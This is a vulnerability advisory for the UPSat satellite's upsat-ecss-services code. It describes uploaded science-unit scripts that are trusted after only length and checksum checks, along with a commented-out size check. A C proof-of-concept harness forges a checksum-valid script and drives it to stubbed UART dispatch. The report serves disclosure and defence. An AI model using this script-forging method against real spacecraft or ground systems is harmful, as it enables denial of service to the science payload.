### Overview

- Vendor : Libre Space Foundation, UPSat project
- Product : upsat-ecss-services
- Version : master, commit 616003e
- Vulnerability Class : Improper Input Validation (CWE-20) and Download of Code Without Integrity Check (CWE-494)

### Description

A vulnerability was identified in the UPSat upsat-ecss-services mass-storage service. A script uploaded through the ST[15] mass-storage service is validated only for length consistency and the Fletcher checksum; the load path does not validate the commands' semantics or their timing. A script that satisfies those two checks is marked structurally and logically valid (`valid_str = valid_logi = true`), parsed by `su_next_cmd`, and dispatched to the science-unit UART by `su_cmd_handler`. The execution surface is bounded by the 15-command `SU_*` whitelist, so the achievable effects are limited to whitelisted operations such as repeatedly power-cycling the science payload for denial of service, or misusing payload data channels. The upstream project is https://github.com/librespacefoundation/upsat-ecss-services.

### Vulnerability details

The upload is reachable with ordinary telecommand frames. The rule-table scan in `50_runs/upsat/logs/04_tool_rediscover.log` records seven `well-formed` cases, one for each slot `SU_SCRIPT_1` through `SU_SCRIPT_7`, at lines 3247, 3261, 3275, 3289, 3303, 3317 and 3331; each line is a `HIT GRAMMAR/SU_SCRIPT_n/well-formed` verdict for slot `n`.

Each case follows the real path: raw TC bytes → `unpack_pkt` verification → routing to the ST[15] service → `mass_storage_storeFile` → `f_read` readback in `mass_storage_su_load_api` → `handle_script_upload` / `su_load_specific_script` marking the script valid → after the frame, the background consumer `sched_tick` parses the loaded buffer with `su_next_cmd` and calls `su_cmd_handler` → `HAL_su_uart_tx` (the UART stub prints the bytes it received).

All seven slots report `valid_str=1 valid_logi=1`. The scanner's oracle records ACCEPT only when both conditions hold (`40_tools/pusfuzz/oracle/upsat_scan.py:548-551`): the slot's `valid_str` and `valid_logi` are 1, and the UART stub output contains the `DE AD BE EF` marker carried by the script's `SU_SCI` command. The seven ACCEPT lines therefore record trust and dispatch of the uploaded script, not merely a successful store.

Line 3247, for `SU_SCRIPT_1`:

```text
3247  HIT  GRAMMAR/SU_SCRIPT_1/well-formed  ... | ACCEPT: 仅经长度与校验检查的脚本体被标记有效并派发到科学单元
```

The load validation at `services/mass_storage_service.c:585-595` checks only that the stored size equals the declared script length and that the Fletcher checksum is zero:

```c
    /* size == script_len  and  ((sum2 << 8) | sum1) == 0   (Fletcher checksum) */
```

`core/su_mnlp.c:307-328` marks the script structurally and logically valid immediately after a successful load, with no semantic or temporal validation (source comment: "we assume that scripts are logically valid"):

```c
    valid_str = true;
    valid_logi = true;
```

`core/su_mnlp.c:698` onward parses `cmd_id` against the 15-command whitelist and copies the script's parameters verbatim into the command array; `su_cmd_handler` dispatches the command to the science-unit UART by `HAL_su_uart_tx` (`core/su_mnlp.c:650`).

### PoC

PoC environment: Ubuntu host with gcc; the UPSat upsat-ecss-services source tree. The attached `poc/fatfs_shim.c` is the in-memory FatFs shim and the attached `poc/stubs.c` holds the FreeRTOS/HAL stubs. Build inside the source tree so the relative include paths resolve.

```bash
cd <path-to-upsat-source-tree>
bash harness_p3/build_p3.sh          # expect BUILD_RC=0, outputs harness_p3/p3_chain1
./harness_p3/p3_chain1
```

`harness_p3/build_p3.sh`, attached as `poc/build_p3.sh`, compiles `harness_p3/main.c`, `harness_p3/fatfs_shim.c` and `harness_p3/stubs.c` together with the real target sources (`services/mass_storage_service.c`, `core/su_mnlp.c`). The source is `harness_p3/main.c`, attached as `poc/main.c`:

```c
#include <stdio.h>
#include <string.h>

#include "services.h"
#include "su_mnlp.h"

extern SAT_returnState mass_storage_storeFile(MS_sid sid, uint32_t file, uint8_t *buf, uint16_t *size);
extern void shim_reset(void);
extern unsigned int shim_len(void);

static void build_script(uint8_t *b, uint16_t *out_len) {
    memset(b, 0, 64);
    uint16_t L = 24;
    b[0] = (uint8_t)(L & 0xFF);
    b[1] = (uint8_t)(L >> 8);
    b[2] = 0; b[3] = 0; b[4] = 0; b[5] = 0;      /* start_time */
    b[6] = 0x11; b[7] = 0x22; b[8] = 0x33; b[9] = 0x44; /* file_sn */
    b[10] = 0x01;                                  /* sw_ver=1, su_id=0 */
    b[11] = 0x01;                                  /* script_type=1 */
    /* seq1: dt_sec=0, dt_min=0, cmd=SU_SCI(0x08), len=1, param=0xAA */
    b[12] = 0; b[13] = 0; b[14] = SU_SCI_CMD_ID; b[15] = 1; b[16] = 0xAA;
    /* EOT at 17 */
    b[17] = 0; b[18] = 0; b[19] = SU_OBC_EOT_CMD_ID; b[20] = 0;
    b[21] = 0;                                      /* pad */
    /* Fletcher: make sum1==sum2==0 (including the last two bytes) */
    uint16_t s1 = 0, s2 = 0;
    for (uint16_t i = 0; i < L - 2; i++) { s1 = (s1 + b[i]) % 255; s2 = (s2 + s1) % 255; }
    uint8_t c0 = (uint8_t)((255 - ((s1 + s2) % 255)) % 255);
    uint8_t c1 = (uint8_t)(s2 % 255);
    b[L - 2] = c0; b[L - 1] = c1;
    *out_len = L;
}

int main(void) {
    uint8_t script[64];
    uint16_t len = 0;
    build_script(script, &len);

    /* Stage A: storeFile has no upper-bound check (the *size < _MAX_SS guard is commented out) */
    shim_reset();
    {
        uint8_t big[3000];
        memset(big, 0x41, sizeof(big));
        uint16_t sz = 3000;
        SAT_returnState r = mass_storage_storeFile(SU_SCRIPT_1, 0, big, &sz);
        printf("A_STORE_3000 ret=%d written=%u\n", (int)r, shim_len());
    }

    /* Stage B: upload a structurally-valid attacker script -> trusted on load */
    shim_reset();
    {
        uint16_t sz = len;
        SAT_returnState r = mass_storage_storeFile(SU_SCRIPT_1, 0, script, &sz);
        printf("B_STORE ret=%d written=%u\n", (int)r, shim_len());
    }

    struct _MNLP_data *m = &MNLP_data;
    printf("B_VALID_STR=%u B_VALID_LOGI=%u\n",
           (unsigned)m->su_scripts[0].valid_str, (unsigned)m->su_scripts[0].valid_logi);
    printf("B_HDR len=%u start=%u sn=0x%08X sw=%u su=%u type=%u md=%u xsum=0x%04X\n",
           (unsigned)m->su_scripts[0].scr_header.script_len,
           (unsigned)m->su_scripts[0].scr_header.start_time,
           (unsigned)m->su_scripts[0].scr_header.file_sn,
           (unsigned)m->su_scripts[0].scr_header.sw_ver,
           (unsigned)m->su_scripts[0].scr_header.su_id,
           (unsigned)m->su_scripts[0].scr_header.script_type,
           (unsigned)m->su_scripts[0].scr_header.su_md,
           (unsigned)m->su_scripts[0].scr_header.xsum);

    /* Stage C: loaded buffer parsed into a telecommand sequence (attacker params go verbatim into command[]) */
    {
        science_unit_script_sequence seq;
        uint16_t ptr = 12;
        memset(&seq, 0, sizeof(seq));
        SAT_returnState r1 = su_next_cmd(m->su_scripts[0].file_load_buf, &seq, &ptr);
        printf("C_CMD1 ret=%d dt=%u/%u cmd=0x%02X len=%u p0=0x%02X ptr=%u\n",
               (int)r1, seq.dt_sec, seq.dt_min, seq.cmd_id, seq.len, seq.command[2], ptr);
        SAT_returnState r2 = su_next_cmd(m->su_scripts[0].file_load_buf, &seq, &ptr);
        printf("C_CMD2 ret=%d cmd=0x%02X ptr=%u\n", (int)r2, seq.cmd_id, ptr);
        SAT_returnState r3 = su_next_cmd(m->su_scripts[0].file_load_buf, &seq, &ptr);
        printf("C_CMD3 ret=%d (SATR_EOT=%d)\n", (int)r3, (int)SATR_EOT);
        /* Stage D: command dispatched to the SU UART (stub records the bytes) */
        memset(&seq, 0, sizeof(seq));
        ptr = 12;
        su_next_cmd(m->su_scripts[0].file_load_buf, &seq, &ptr);
        SAT_returnState rd = su_cmd_handler(&seq);
        printf("D_DISPATCH ret=%d\n", (int)rd);
    }
    return 0;
}
```

### Observation

The upload write path takes the declared length from the packet (`services/mass_storage_service.c:195`) and passes it to `mass_storage_storeFile()` at `:200`; the single-write upper-bound check at `:366` is commented out:

```c
    uint16_t size = pkt->len - 3;                          /* line 195 */
    ...
    res = mass_storage_storeFile(sid, 0, &pkt->data[3], &size);   /* line 200 */
    ...
    //if(!C_ASSERT(*size > 0 && *size < _MAX_SS) == true) { return SATR_ERROR; }   /* line 366, commented out */
```

A direct 3000-byte call to `mass_storage_storeFile` reaches the store function, which shows the commented-out `_MAX_SS` check. The same blob then fails the load-time `ASSERT size == script_len` (`ASSERT file=7 line=585 expr=size == script_len`) and is not loaded. The 3000-byte call is therefore a write-side observation: it does not establish trust or execution, which the vulnerability details above cover with real frames.

A script slot must be empty before the upload: the same function calls `f_stat` and returns `SATRF_EXIST` when the file already exists (`services/mass_storage_service.c:394-399`).

The screenshot shows the write-side harness output: the 3000-byte store, the load-time assertion that rejects the blob, and the direct-call stages.

![1796480155375](image/mass_storage_script_trust/1796480155375.png)

In the direct call the target code accepts the oversized upload; the same blob then fails the load-time assertion `size == script_len`. The `SU_UART_TX` line is a stub echo of the `HAL_su_uart_tx` arguments, not a record of bytes physically transmitted by target hardware.

The load evidence is a same-process `f_write` followed by `f_read` readback. Persistence of the stored script across a reboot was not tested, and this report does not claim it. The achievable impact is bounded by the 15-command `SU_*` whitelist described above.
